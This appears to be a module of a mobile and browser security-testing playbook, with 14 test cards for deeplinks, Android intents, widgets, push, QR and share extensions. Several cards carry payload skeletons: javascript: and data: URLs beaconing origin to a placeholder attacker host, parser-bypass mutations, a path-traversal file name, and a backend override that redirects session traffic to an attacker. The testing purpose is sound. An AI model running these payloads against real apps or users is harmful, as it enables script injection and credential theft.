---
description: >-
  14 test cards for deeplinks, intents, widgets, push, QR, share and deferred
  links: dangerous schemes, sibling parameters, parser differentials, debug and
  override URLs.
---

# EXT · Inbound External Entry Points (Deeplinks, Intents, Widgets, Push, QR, Share)

Everything _outside the tab_ that can make the app load a URL or run an action is an entry point: custom schemes, universal/app links, Android intents, widgets, push payloads, QR/camera results, share and action extensions, assistant shortcuts, deferred deep links. This module tests whether external input is **validated at the sink** or only at the entry point someone remembered to fix.

**Root cause pattern:** validation lives at each entry point, not at the sink; one entry point is patched and its siblings (another parameter, a widget, a push action) keep the old behaviour; external input is promoted to a _trusted, browser-initiated_ navigation.

**Attacker models:** `L` link delivered from outside (web page, message, QR, push) · `A` co-installed app. **Typical programs that pay:** app/mobile programs ("mutable deeplink", "load arbitrary URL in WebView"), browser programs (when it becomes UXSS or a spoof).

{% hint style="info" %}
**Start here.** EXT-01 (build the entry-point → sink map), then EXT-02/03 on every parameter of every scheme, then EXT-12 (debug/cheat/flag URLs shipped in release). Fixes are almost always applied to the entry point that was reported — **always test the siblings**.
{% endhint %}

{% hint style="warning" %}
**Android quoting:** `adb shell` re-parses the command line. URLs containing `&`, `;`, `#` or spaces need nested quotes: `adb shell am start -a android.intent.action.VIEW -d "'<url>'" <package>`.
{% endhint %}

| ID     | Case                                                                  | Attacker | Gesture | Oracle                   | Typical program fit |
| ------ | --------------------------------------------------------------------- | -------- | ------- | ------------------------ | ------------------- |
| EXT-01 | Entry-point → sink map                                                | —        | —       | recon                    | recon               |
| EXT-02 | Dangerous schemes through "open URL" parameters                       | L        | G0      | execution-context beacon | browser / app       |
| EXT-03 | Sibling parameters and sibling actions                                | L        | G0      | execution-context beacon | app                 |
| EXT-04 | Parser differentials (case, whitespace, encoding, nesting)            | L        | G0      | header log / beacon      | app                 |
| EXT-05 | Widgets, quick actions, assistant intents, shortcuts, handoff         | L, A     | G0–G1   | beacon                   | app                 |
| EXT-06 | Push payload URLs and notification actions                            | L        | G1      | beacon                   | app                 |
| EXT-07 | QR / camera / OCR / NFC detected links                                | L        | G1–G2   | beacon                   | app                 |
| EXT-08 | Share and action extensions                                           | A, L     | G2      | beacon                   | app                 |
| EXT-09 | Universal/app-link path patterns forwarding to arbitrary targets      | L        | G0      | header log               | app                 |
| EXT-10 | Deferred deep links, install referrer, attribution payloads           | L        | G0      | beacon                   | app                 |
| EXT-11 | Android intents: exported activities and extras                       | A, L     | G0      | native result            | app                 |
| EXT-12 | Debug / cheat / flag / backend-override URLs in release builds        | L        | G0      | header log               | app (high)          |
| EXT-13 | State-dependent handling (first run, logged out, private, cold start) | L        | G0      | beacon                   | app                 |
| EXT-14 | Clipboard "open copied link"; drag and drop                           | A        | G1–G2   | beacon                   | app                 |

<details>

<summary><strong>EXT-01 — Entry-point → sink map: every scheme, link domain, intent filter and its handler</strong></summary>

**Why it works (as a method):** you cannot find the unfixed sibling without the full list.

**Attacker / gesture:** — · **Class:** recon

**Steps**

1. **iOS:** `plutil -p <App>.app/Info.plist` → `CFBundleURLTypes`, `LSApplicationQueriesSchemes`, `CFBundleDocumentTypes`; `codesign -d --entitlements :- <App>.app` → `com.apple.developer.associated-domains`; list `PlugIns/*.appex` and `NSExtensionPointIdentifier` of each. **Android:** `aapt2 dump xmltree --file AndroidManifest.xml <apk>` or `apktool d`; list `<intent-filter>` with `VIEW`/`BROWSABLE`, exported components, `<data>` hosts/paths.
2. Fetch the association file of every link domain: `https://<domain>/.well-known/apple-app-site-association`, `https://<domain>/.well-known/assetlinks.json`.
3. In the binary/strings, collect parameter names per scheme (`rg -o "(url|uri|link|text|query|redirect|return|target|open)[a-z_]*="`), plus handler class names (`*URLHandler`, `*DeepLink*`, `*Router*`).
4. Output the table: `entry | parameters | handler | sink (load in tab / privileged view / external app / JS eval / file) | state needed`.

**Oracle:** the table itself.

**Sweep:** one row per extension — they are separate binaries with their own URL handling (EXT-05/08).

**Kill rules:** none; do not report inventories.

**Chains to:** EXT-02…EXT-14 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>EXT-02 — Dangerous schemes through "open URL" parameters</strong></summary>

**Why it works:** the handler passes the parameter to the tab's load function without restricting it to http(s), so external input is treated like a user-typed navigation.

**Attacker / gesture:** `L` · `G0` · **Class:** CWE-939 / CWE-79 → UXSS tier if a cross-origin read is shown, else "deeplink abuse"

**Steps**

1. Open a victim-origin marker page in the app (a page of yours that holds a planted secret in `localStorage` and a cookie).
2. Deliver the deeplink: iOS `xcrun devicectl device process launch --device <UDID> --payload-url '<scheme>://<action>?<param>=<payload>' <bundle-id>`; simulator `xcrun simctl openurl booted '<url>'`; Android `adb shell am start -a android.intent.action.VIEW -d "'<url>'" <package>`.
3. Read the listener.

**Payload skeleton**

```
javascript:navigator.sendBeacon('https://<attacker-host>/log?case=EXT-02',location.origin)
data:text/html,<script>navigator.sendBeacon('https://<attacker-host>/log?case=EXT-02-data',location.origin)</script>
```

Also try `blob:`, `file:///`, `about:blank#…`, `view-source:https://…`, internal schemes of the app.

**Oracle:** execution-context beacon — `origin` equals the victim origin (UXSS) or reveals a privileged scheme.

**Controls:** negative: an https value loads normally. Positive: none needed.

**Differential baseline:** an upstream browser has no such scheme; if it accepts equivalent input in its own scheme, report upstream.

**Sweep:** every parameter name from EXT-01; scheme case; private mode (EXT-13).

**Kill rules:** script runs only in a blank/opaque origin with access to nothing; needs the user to paste into the omnibox.

**Impact:** read a planted marker from your own victim-origin tab → UXSS tier; otherwise a deeplink that loads attacker content in a trusted view (app-program "phishing via WebView").

**Chains to:** ISO-01, SPF-08, BRG-12 · **Prior art:** CVE-2024-26283, CVE-2024-1563.

</details>

<details>

<summary><strong>EXT-03 — Sibling parameters and sibling actions on the same scheme</strong></summary>

**Why it works:** the fix for `open-url` was applied to that one parameter; `open-text`, widget URLs, "top sites" actions and search shortcuts go through different handlers into the same loader.

**Attacker / gesture:** `L` · `G0` · **Class:** CWE-20

**Steps**

1. For each scheme, enumerate _actions_ (`open`, `search`, `text`, `widget`, `settings`, `qr`, `share`) and _parameters_ (EXT-01 table).
2. Replay the EXT-02 payload set against each (action × parameter) pair; record loads, searches, errors.
3. Test search-style parameters with scheme-looking text: `text=about://`, `text=javascript:…`, `text=tel:…` — handlers that "guess" whether text is a URL often open it.

**Payload skeleton**

```
<scheme>://open-text?text=about://
<scheme>://widget-open?url=javascript:…
<scheme>://search?q=data:text/html,…
```

**Oracle:** execution-context beacon, or the omnibox/page showing an internal or arbitrary-scheme target (UI-vs-origin pair).

**Controls:** the known-fixed parameter is rejected; the sibling is not.

**Sweep:** every pair; plus URL-shaped values inside _other_ fields (title, referrer).

**Kill rules:** the sibling merely performs a web search with the text.

**Impact:** same as EXT-02 for the sibling; state clearly it is a _variant_ of a fixed bug (dedupe note).

**Chains to:** EXT-02, SPF-08 · **Prior art:** CVE-2025-54144 (a second action of the same app scheme — text search — opened arbitrary and internal URLs), CVE-2025-5020 (URLs using the app's internal non-HTTP schemes, opened from other apps, spoofed the displayed address).

</details>

<details>

<summary><strong>EXT-04 — Parser differentials: case, whitespace and control characters, encoding, nesting, userinfo</strong></summary>

**Why it works:** the app validates with one parser (string checks, a regex, `NSURL`) and loads with another (engine). Anything the validator misreads passes.

**Attacker / gesture:** `L` · `G0` · **Class:** CWE-20 / CWE-436

**Steps**

1. Take a blocked value (`javascript:`) and an allowed one (`https://<allowed-host>/`) and mutate (list below).
2. Deliver each; log which load, which are blocked, which reach the engine in modified form (hook `NSURL`/`Uri` creation if possible).

**Payload skeleton (mutation list)**

```
JaVaScRiPt:…            java\tscript:…        java%0ascript:…
 javascript:…  (leading space/NUL/C0 chars)   %6aavascript:…  (partial encoding)
%256aavascript:…  (double encoding)          https://<allowed-host>@<attacker-host>/
https://<attacker-host>\@<allowed-host>/     <scheme>://open?url=<scheme>://open?url=…  (nested)
https://<allowed-host>/%2e%2e/…              https://<allowed-host>.<attacker-host>/
```

**Oracle:** execution-context beacon / header log at the listener.

**Controls:** the unmodified blocked value is blocked.

**Differential baseline:** the same mutation against the upstream browser's omnibox shows how the engine itself parses it — only vendor-layer differences count.

**Kill rules:** only the user-typed path accepts the mutation.

**Chains to:** EXT-02, BRG-05 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>EXT-05 — Widgets, quick actions, assistant intents, shortcuts, search-index and handoff activities</strong></summary>

**Why it works:** each is a separate code path (often a separate extension binary) that ends in the same "open this URL" call, frequently written later and reviewed less.

**Attacker / gesture:** `L`, `A` · `G0–G1` · **Class:** CWE-20

**Steps**

1. Find the URL payloads these surfaces use: widget `widgetURL`/`Link`, quick-action `userInfo`, App Intent parameters, `NSUserActivity` (`webpageURL`, `userInfo`), Spotlight attributes.
2. For widgets: a malicious _other_ app can't write the widget's URL, but a **link opened from outside** using the widget's URL scheme can: replay the widget's URL format with your payloads (EXT-02 set).
3. For Siri/Shortcuts: create a shortcut that passes your text to the app's intent; check URL/command handling.
4. For handoff/continuation: craft an `NSUserActivity` of the right type in a test app, or replay its URL form.

**Oracle:** execution-context beacon or opened target.

**Controls:** documented values behave normally.

**Kill rules:** only the user's own widget configuration can set the URL.

**Chains to:** EXT-02, CFG-02 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>EXT-06 — Push payload URLs and notification action buttons</strong></summary>

**Why it works:** the notification's destination URL is read from the payload and opened with the app's trusted navigation, often without a scheme check; action buttons add more handlers.

**Attacker / gesture:** `L` (remote push) · `G1` (tap) · **Class:** CWE-20

**Steps**

1. Static first: locate the notification response handler (`didReceive response` / `onNewIntent`) and the payload keys it reads (`url`, `deeplink`, `link`).
2. You usually cannot send a push to a stranger's device. In the lab, deliver a **local notification** with the same payload shape (test app or `xcrun simctl push <device> <bundle-id> payload.apns` on the simulator) and tap it.
3. Try the EXT-02 set in the URL keys.

**Payload skeleton (simulator)**

```json
{"aps":{"alert":"test"},"url":"javascript:navigator.sendBeacon('https://<attacker-host>/log?case=EXT-06',location.origin)"}
```

```
xcrun simctl push booted <bundle-id> payload.apns
```

**Oracle:** execution-context beacon after the tap.

**Controls:** an https URL opens normally.

**Kill rules:** only the vendor's push service can set the key _and_ there is no way for an attacker to influence it (content injection into a vendor-composed push is a separate, server-side issue).

**Chains to:** EXT-02 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>EXT-07 — QR, camera, OCR, image-detected links, NFC</strong></summary>

**Why it works:** the scanner returns a string; the code that opens it was written by the camera/lens team, not the browser team, and may skip the scheme check or open internal/app schemes.

**Attacker / gesture:** `L` · `G1–G2` (scan and tap) · **Class:** CWE-20

**Steps**

1. Generate QR codes for the EXT-02 payload set (`qrencode -o qr.png '<payload>'`); display them on a second screen or print.
2. Scan with every scanner entry in the app (in-app QR, search-by-camera/lens, share-to-assistant image, "scan document").
3. Observe whether detected text is opened directly, shown as a chip, or auto-launched; check the confirm UI text vs the real destination (UI-vs-origin pair).

**Payload skeleton:** QR contents = `javascript:…`, `<scheme>://…` (app's own and other apps'), `tel:`, `https://<allowed-host>@<attacker-host>/`.

**Oracle:** execution-context beacon, or the other app/scheme opened without a prompt.

**Controls:** a plain https QR opens normally with a visible URL.

**Kill rules:** the app shows the full real URL and requires a tap to open it (that is the design).

**Chains to:** NAV-06, SPF-11 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>EXT-08 — Share and action extensions, "open in" hand-off of text, URLs and files</strong></summary>

**Why it works:** extensions run in separate processes, receive attacker-influenced content (shared page, selected text, file) and hand it to the host app through a shared container or a custom scheme.

**Attacker / gesture:** `A`, `L` · `G2` · **Class:** CWE-20 / CWE-22

**Steps**

1. List extension activation rules (`NSExtensionActivationRule`) and what they accept (URL, text, image, file).
2. Share a crafted page/URL/file from Safari, Files and another app; observe the host app's reaction (loads URL, searches text, imports file).
3. Inspect the hand-off channel: URL scheme with a payload, shared `UserDefaults`, a file in the app-group container — can a _different_ app write there?

**Payload skeleton:** shared URL = EXT-02 set; shared file name = `../../Library/x` (see DLF-01).

**Oracle:** execution-context beacon, or file written outside the intended folder.

**Controls:** normal share behaves.

**Kill rules:** needs write access to the app-group from another team's app (not possible without privileges).

**Chains to:** LOC-04, DLF-06 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>EXT-09 — Universal/app-link path patterns forwarding to arbitrary targets; association-file gaps</strong></summary>

**Why it works:** a verified link domain is trusted by the OS; any open redirect, `/open?url=` or wildcard path on it becomes a _trusted_ entry that carries attacker data into the app. Association files also list team IDs and paths that may include dev/staging apps.

**Attacker / gesture:** `L` · `G0` · **Class:** CWE-601 (chain) / CWE-346

**Steps**

1. Fetch the association file (EXT-01); list every path pattern, including wildcards and `exclude` rules; list all app IDs (staging/in-house builds?).
2. For each path pattern, hit it on the domain with attacker parameters: does the page redirect to `<attacker-host>`, reflect HTML, or hand the URL to the app?
3. Open the link from Notes/Messages (not from the same domain) and see whether the app opens and where the target lands.

**Oracle:** header log (the domain redirects to you) + the app opening the attacker URL in a trusted view.

**Controls:** a path that is excluded in the file opens in the browser instead of the app.

**Kill rules:** an open redirect alone is excluded by most programs — keep it as a chain ingredient (BRG-11, AUTH-02) unless the app-open step shows impact.

**Chains to:** BRG-11, AUTH-02 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>EXT-10 — Deferred deep links, install referrer and attribution-SDK payloads</strong></summary>

**Why it works:** the "deferred" path replays a link after install/first run through an SDK callback; it often skips the validation/filter the direct path applies, and the payload is attacker-influenced (it travels through a web redirect/click URL).

**Attacker / gesture:** `L` · `G0` · **Class:** CWE-20

**Steps**

1. Find the SDK (attribution/analytics) and the handler of its "deep link / deferred deep link" callback; note the payload fields it reads (confirm exact names against the target's SDK docs or binary).
2. Compare the direct handler with the deferred handler: same checks?
3. Simulate: on a fresh install, open the click URL that carries your payload first (Android: `adb shell am broadcast -a com.android.vending.INSTALL_REFERRER --es referrer '<payload>' -n <package>/<receiver>`), then launch; iOS: attribution links usually need the SDK's test mode.

**Oracle:** execution-context beacon on first launch.

**Controls:** direct deeplink with the same payload is blocked.

**Kill rules:** the SDK sanitises to http(s) before the app sees it.

**Chains to:** EXT-02 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>EXT-11 — Android intents: exported activities, extras, selectors, pending intents, task affinity</strong></summary>

**Why it works:** exported activities take extras (fallback URL, headers, POST body, `Intent` objects) from any app; an embedded `Intent` extra redirected by the app ("intent redirection") reaches non-exported components.

**Attacker / gesture:** `A`, `L` · `G0` · **Class:** CWE-926 / CWE-927

**Steps**

1. List exported components (`adb shell pm dump <package> | rg -A3 "exported=true"` or the manifest from EXT-01).
2. Launch each with extras: `adb shell am start -n <package>/<activity> --es url "'<url>'" --es <key> <value>`; try `--ei`, `--ez`, `--esa`, and a `Parcelable`/`Intent` extra from a test app.
3. For browsers: `intent://<host>/<path>#Intent;scheme=<scheme>;package=<package>;S.browser_fallback_url=<url>;end`.

**Oracle:** native result (component reached; URL loaded; file opened).

**Controls:** non-exported components refuse; exported ones respond.

**Kill rules:** component only opens a public https page; extras ignored.

**Chains to:** NAV-03, DLF-07 · **Prior art:** CVE-2022-28799 (mobile app: unvalidated deeplink forced an arbitrary URL into a WebView exposing a JavaScript bridge — one-click account takeover).

</details>

<details>

<summary><strong>EXT-12 — Debug, cheat, feature-flag and backend-override URLs present in release builds</strong></summary>

**Why it works:** developer tooling (cheat URLs that import a feature config, custom-backend handlers, log-upload links, crash triggers) is registered in the same router as production links and only _hidden_ by an unlinked route name.

**Attacker / gesture:** `L` · `G0` · **Class:** CWE-489 / CWE-912

**Steps**

1. From strings/class names find the handlers (`*Cheat*`, `*Debug*`, `*Override*`, `*Internal*`, host/backend/environment override keys, `config` import).
2. Recover the URL grammar: runtime hooks that log parsed `host`/`path`/`query` while you fire candidate URLs show the first handler that does _not_ bail; or read the generating UI (QR/share of a config).
3. Check gating: build type, internal-flag, or a signature/secret in the URL? Try without it.
4. If it changes the backend or host overrides, point it at `<attacker-host>` and watch for session headers/cookies in the listener.

**Payload skeleton**

```
<scheme>://<debug-host>?<backend-override-param>=//<attacker-host>
<scheme>://<cheat-host>/<features-path>?<config-blob>
```

**Oracle:** header log — requests with session/auth headers reach `<attacker-host>`; or a flag that disables a check is observably set.

**Controls:** the same link in a build/state where the handler is documented as gated.

**Kill rules:** handler exists but is a no-op in release; requires an internal account/flag; only changes cosmetic flags.

**Impact:** backend/host redirection with credentials = top of the app-program table; feature-flag import that disables security checks = high.

**Chains to:** CFG-04, CFG-05, BRG-12 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>EXT-13 — State-dependent handling: first run, logged out, private mode, locked, cold start, restoration</strong></summary>

**Why it works:** link handling differs by state — before onboarding finishes, in private tabs, while the app is locked, after a crash restore — and the unusual states skip checks.

**Attacker / gesture:** `L` · `G0` · **Class:** CWE-693

**Steps**

1. For the best EXT-02/03 cases, repeat in: fresh install (before consent/onboarding), logged out, logged in, private mode, app locked (biometric/passcode), cold start vs warm, with a pending crash-restore.
2. Record per state whether the URL loads, which tab type, and whether prompts differ.

**Oracle:** the same oracle as the base case, per state.

**Controls:** base state result.

**Kill rules:** none; log differences.

**Chains to:** EXT-02, TRU-08 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>EXT-14 — Clipboard "open copied link" and drag-and-drop from other apps</strong></summary>

**Why it works:** features that auto-detect a copied link or accept drops create an entry point that bypasses the URL-scheme handlers entirely (and any validation placed there).

**Attacker / gesture:** `A` · `G1–G2` · **Class:** CWE-20

**Steps**

1. Copy EXT-02 payloads to the pasteboard from another app; open the browser and observe "open copied link" chips/banners; tap them.
2. iPad / split view: drag a link (`javascript:` anchor) from another app onto the address bar/tab area.
3. Check whether the pasteboard is _read silently_ (iOS paste banner) and whether the content is displayed as-is.

**Oracle:** execution-context beacon after the single tap; UI-vs-origin pair for the banner text.

**Controls:** https link opens normally.

**Kill rules:** requires the user to paste into the omnibox themselves.

**Chains to:** NAV-07, SPF-08 · **Prior art:** CVE-2024-31393.

</details>

## Sweeps and chains

* **Sibling sweep:** entry point × parameter × payload = one matrix; run it unattended with the Phase-2 runner.
* **Chains:** EXT-02 → ISO-01 (UXSS proof); EXT-12 → CFG-05 → AUTH-06 (traffic redirection with credentials); EXT-09 (open redirect) → BRG-11 → BRG-12.
* **Regression lane:** diff the scheme list, parameter list and association files between releases; new handlers are new surface.

## Kill rules for this module

* [ ] The link only opens an ordinary https page and nothing else → not a finding.
* [ ] Needs the victim to paste/type the value themselves → not an external entry point.
* [ ] The payload runs only in an opaque origin with no data access → no UXSS; consider as a spoof (SPF) only if the omnibox lies.
* [ ] Fix already applied to the sibling you found in the same release → dedupe.
* [ ] Needs jailbreak/root, a custom build or an app the program excludes → kill.

## References

CVE-2024-26283 · CVE-2024-1563 · CVE-2024-10474 · CVE-2025-54144 · CVE-2025-5020 · CVE-2024-31393 · CVE-2022-28799.
